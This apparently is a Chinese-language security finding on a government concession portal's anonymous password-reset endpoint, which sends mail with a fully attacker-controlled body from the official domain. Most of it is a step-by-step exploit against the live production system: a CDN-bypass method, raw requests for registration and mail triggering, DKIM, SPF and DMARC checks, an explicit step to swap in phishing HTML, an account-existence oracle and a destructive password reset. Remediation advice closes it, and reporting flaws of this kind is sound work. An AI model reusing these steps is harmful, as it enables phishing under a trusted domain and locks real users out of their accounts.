# SIFEP 生产门户 esqueciSenha 匿名驱动官方域发信，正文完全可控（DKIM/SPF/DMARC 对齐）

## 结论（一句话）

`POST /sifep-portal/ws/loginPortal/esqueciSenha` 在鉴权白名单外（只需前端硬编码 `authCode: 4`），
零凭据调用即可让目标系统**经内部 Postfix 向任意外部邮箱真实投递** `From: sifep@caixa.gov.br`
的邮件；请求体字段 `conteudo` 被**原样写入邮件 HTML 正文**，且该邮件经 `OpenDKIM` 以
`d=caixa.gov.br` 签名、发信 IP 落在组织 SPF 段内、DMARC 对齐通过 —— 收件端会判为**合法的官方来信**。
构成「官方域名发信能力 + 任意正文/HTML 的钓鱼跳板」。

## 与既有条目的关系（重要修正）

同平台已有条目 `sifep-esquecisenha-anon-external-mail-relay-internal-topolog`（id=1591，打的是
`des.cedesrj.mobilidade.<org>` 测试环境，定级 low），当时的结论是「重置邮件正文是空模板，
只回显收件地址」。

本次生产验证表明该判读**不成立**：那次请求的 `conteudo` 恰好填的是收件地址，
而正文里出现的那「一行收件地址」其实就是 `conteudo` 的回显 —— `conteudo` 是**完全可控的正文**。
本文按生产证据重定级为 high（品牌发信滥用面），并补齐 1591 未做的 DKIM/SPF/DMARC 密码学验证。
两环境共用同一后端组件，测试环境的结论应以此为准。

## 前置条件

- SIFEP 门户 443 可达；生产入口本例 `www.concessoes.caixa.gov.br` → 源站 `200.201.160.61`。
- **必须**原生 socket+TLS 直连源站（`server_hostname=` 固定 SNI），或
  `curl --noproxy '*' --resolve <host>:443:<origin_ip>`。走 Azion/CDN/系统代理会拿到
  403/502 或假 200 —— 本类目标第一误报源。
- 一个自控外部收件箱。实测用 `api.mail.tm`：`POST /accounts` 建号 → `POST /token` 取 Bearer
  → `GET /messages`、`GET /sources/<id>` 拉原始 MIME。
- 一个 mod-11 校验位正确的 CPF（现生成）+ 可复用 CNPJ（如 `11222333000181`）。
- 只需 `authCode: 4` 与 `Content-Type: application/json`；**无需任何账号/会话/Cookie**。

## 1) 匿名注册任意外部域名邮箱（服务端不校验邮箱域名/所有权）

```http
POST /sifep-portal/ws/loginPortal/cadastrar HTTP/1.1
Host: www.concessoes.caixa.gov.br
authCode: 4
Content-Type: application/json
Connection: close

{"email":"<ATTACKER_MAILBOX>","nomecompleto":"QA MAIL CLOSURE",
 "senha":"<REDACTED>","confirmasenha":"<REDACTED>",
 "cpf":"<VALID_CPF>","tipoUsuarioId":3,"cnpj":"11222333000181",
 "telefoneFixo":"6133334444","telefoneCelular":"61999998888",
 "ufId":27,"municipioId":5514,"orgaoId":1,"abrangenciaId":1}
```

```http
HTTP/1.1 200
{"temErro":false,"msgsErro":["Leitura feita com sucesso."]}
```

判据：200 + `Leitura feita com sucesso.` = 外部域名被接受，无域名白名单、无邮箱验证码。
注册后账号为未激活（`icAtivo=0`，登录回 `Usuário inativo`），但记录已入库，足以让下一步发信。

## 2) 匿名触发发信，并把任意内容塞进邮件正文

```http
POST /sifep-portal/ws/loginPortal/esqueciSenha HTTP/1.1
Host: www.concessoes.caixa.gov.br
authCode: 4
Content-Type: application/json
Connection: close

{"email":"<ATTACKER_MAILBOX>","conteudo":"ARTX53844-PROD-CONTROLLED-BODY-7f3a9c"}
```

```http
HTTP/1.1 200
{"temErro":false,"msgsErro":["Nova senha enviada por email."]}
```

`conteudo` 会被逐字写入 `text/html` 正文。先打唯一标记串做取证，确认后再换 HTML 钓鱼内容。
**注意：接口回显「已发信」不等于成立，必须做第 3 步收信取证。**

## 3) 收信取证（判据所在）

用收件箱 API 拉原始 `.eml`（mail.tm 的 `/sources/<id>`），实测关键行：

```text
From: sifep@caixa.gov.br
Return-Path: <sifep@caixa.gov.br>
To: <ATTACKER_MAILBOX>
Subject: SIFEP - Reset de senha
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/simple; d=caixa.gov.br; s=dkim; ...
DKIM-Filter: OpenDKIM Filter v2.11.0 pushapl14.aplicacao.caixa.gov.br 4X...
Received: from DGE7260UX0031.intra.caixa.gov.br [10.216.76.31]
          by pushapl14.aplicacao.caixa.gov.br (Postfix)
Received: from crjpcapllx042.host.trj (localhost.localdomain [127.0.0.1]) ...
          (链路中另有 10.120.68.209)

正文（text/html，逐字）：ARTX53844-PROD-CONTROLLED-BODY-7f3a9c
```

| 观察点 | 实测 | 说明 |
|---|---|---|
| 收件人 | 任意外部域名 | 无域名白名单、无所有权验证 |
| 发件人 | `sifep@caixa.gov.br` | 官方品牌域，Return-Path 同值 |
| 正文 | = 提交的 `conteudo` | **完全可控**，不是空模板 |
| 中继链 | pushapl14[200.201.163.64] + intra 主机 + 私网 10.x | 内部邮件拓扑泄露 |

## 4) 证明「收件端会当成官方合法来信」

```bash
dig +short TXT dkim._domainkey.caixa.gov.br   # v=DKIM1; k=rsa; p=MIIBIjANBg...(2048-bit)
dig +short TXT caixa.gov.br                   # "v=spf1 a mx ip4:200.201.160.0/20 include:spf.protection.outlook.com -all"
dig +short TXT _dmarc.caixa.gov.br            # "v=DMARC1; p=quarantine; pct=100; rua=..."
```

```python
import dkim, dns.resolver
def dnspython_txt(name, timeout=5):
    return dns.resolver.resolve(name, "TXT")[0].to_text().strip('"')
print(dkim.verify(open("raw.eml","rb").read(), dnsfunc=dnspython_txt))  # -> True
```

- DKIM：`d=caixa.gov.br s=dkim`，用官方 DNS 公钥密码学验签 **True**。
- SPF：发信 IP `200.201.163.64` 落在 `ip4:200.201.160.0/20` 内 → pass。
- DMARC：`p=quarantine`，From/DKIM/SPF 同域对齐 → **pass**。

> 前置条件：拉下来的原始 MIME 可能被收件端重排（Haraka/mail.tm 会加首部空行、
> 去掉 boundary 后的 CRLF）。验签前若失败，先还原边界 CRLF 再 `dkim.verify`，
> 不要因收件端重排误判为「签名无效」。

## 5) 附带副作用（一并写进报告）

| 行为 | 回显 | 含义 |
|---|---|---|
| 未注册邮箱 | `200 {"temErro":true,"msgsErro":["Email não cadastrado ou inválido."]}` | 匿名**账号/邮箱存在性 oracle** |
| 已注册邮箱 | `200 {"temErro":false,"msgsErro":["Nova senha enviada por email."]}` | 稳定二分 |
| 多余 DTO 字段 | `400 UnrecognizedPropertyException`（含 `br.gov.caixa.sifep.rs.requisicao.EsqueciSenhaRequisicao`） | 泄露后端包名，只接受 token/email/senha/conteudo |
| `conteudo` 含 CRLF | `200` 但 `temErro:true`，**不发信** | 邮件头注入走不通（已证否） |
| `email` 含 CRLF/逗号 | `Email não cadastrado ou inválido.` | 收件人注入走不通（已证否） |
| 调用后登录 | 原口令失效 | **每次调用把该账号口令重置为未知随机值（破坏性）** |

## 影响面

- 攻击者可自建任意外部邮箱 → 以官方品牌域、带有效 DKIM/SPF/DMARC 向**自己或任意收件人**
  投递任意正文/HTML 的邮件：品牌钓鱼、发票/催缴类社工、垃圾邮件跳板，收件端几乎不会拦。
- 匿名枚举账号是否存在（配合 CPF/邮箱猜解可做定向用户测绘）。
- 泄露内部邮件服务器命名规范与私网网段（10.216.76.31 / 10.120.68.209），为横向提供测绘输入。
- 破坏性副作用：被调用的账号口令被重置为未知随机值。

## 已证否 / 不要走的路线

- 邮件头注入（`conteudo` 或 `email` 里塞 CRLF）→ 前者不发信，后者按未注册处理。
- 指望重置邮件带新口令 → 正文就是 `conteudo`，系统不把口令写进正文（口令是被重置成随机值但不下发）。
- 用 `authCode` 1..10 绕过读端点 → 只有写/发信白名单端点无视它，读端点仍 401。

## 修复建议

- `cadastrar` / `esqueciSenha` 纳入网关真实鉴权，不要用前端常量 `authCode` 当边界。
- 邮箱域名白名单 + 邮箱所有权验证（一次性 token）+ 图形/行为验证码 + 按 IP/邮箱/税号限速。
- 重置邮件正文使用**服务端固定模板**，`conteudo` 只允许枚举值或直接丢弃；重置走一次性签名链接。
- 出站 MTA 剥离内部 `Received` 头（`smtp_header_checks`），发信统一用带 SPF/DKIM/DMARC 的专用子域。
- 未注册/已注册统一回显，消除存在性 oracle。

## 复现留痕（脚本与原始报文）

按本节结构自建即可：`reg.py`（注册）、`trigger.py`（发信）、`mailbox.py`（mail.tm 取信）、
`probe_prod.py`（原生 socket+TLS 探活）、`extra_tests.py`（边界/oracle 对照）、
`prod_raw_1_bytes.eml` / `prod_raw_1_reconstructed.eml`（原始与还原后 MIME）。